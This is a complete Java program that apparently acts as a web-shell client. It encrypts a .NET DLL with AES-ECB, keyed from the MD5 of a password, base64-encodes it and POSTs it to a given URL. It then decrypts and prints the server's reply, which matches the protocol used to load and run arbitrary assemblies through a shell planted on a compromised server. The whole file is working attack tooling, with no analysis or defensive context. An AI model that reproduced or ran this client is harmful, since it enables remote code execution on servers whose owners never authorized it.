import java.io.*;
import java.net.*;
import java.nio.file.*;
import java.security.MessageDigest;
import java.util.Base64;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

/** 直接发一个 .NET DLL（无参数 token）：base64(AES-ECB(dll)) */
public class RawDllClient {
    public static void main(String[] a) throws Exception {
        String url = a[0], pass = a[1];
        byte[] dll = Files.readAllBytes(Paths.get(a[2]));
        String key = md5hex(pass).substring(0, 16);
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key.getBytes("US-ASCII"), "AES"));
        byte[] plain = dll;
        if (a.length > 3) {
            byte[] t = a[3].getBytes("UTF-8");
            byte[] m = new byte[dll.length + t.length];
            System.arraycopy(dll, 0, m, 0, dll.length);
            System.arraycopy(t, 0, m, dll.length, t.length);
            plain = m;
        }
        byte[] body = Base64.getEncoder().encode(c.doFinal(plain));
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/octet-stream");
        conn.getOutputStream().write(body);
        int code = conn.getResponseCode();
        InputStream is = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        if (is != null) { int n; byte[] b = new byte[4096]; while ((n = is.read(b)) > 0) bo.write(b, 0, n); }
        System.out.println("HTTP " + code + " len=" + bo.size());
        System.out.println("resp=[" + new String(bo.toByteArray(), "UTF-8") + "]");
        try {
            Cipher d = Cipher.getInstance("AES/ECB/PKCS5Padding");
            d.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key.getBytes("US-ASCII"), "AES"));
            byte[] dec = d.doFinal(Base64.getDecoder().decode(new String(bo.toByteArray(), "UTF-8").trim()));
            System.out.println("dec=[" + new String(dec, "UTF-8") + "]");
        } catch (Throwable t) { System.out.println("decERR " + t); }
    }
    static String md5hex(String s) throws Exception {
        StringBuilder sb = new StringBuilder();
        for (byte b : MessageDigest.getInstance("MD5").digest(s.getBytes("UTF-8"))) sb.append(String.format("%02x", b));
        return sb.toString();
    }
}
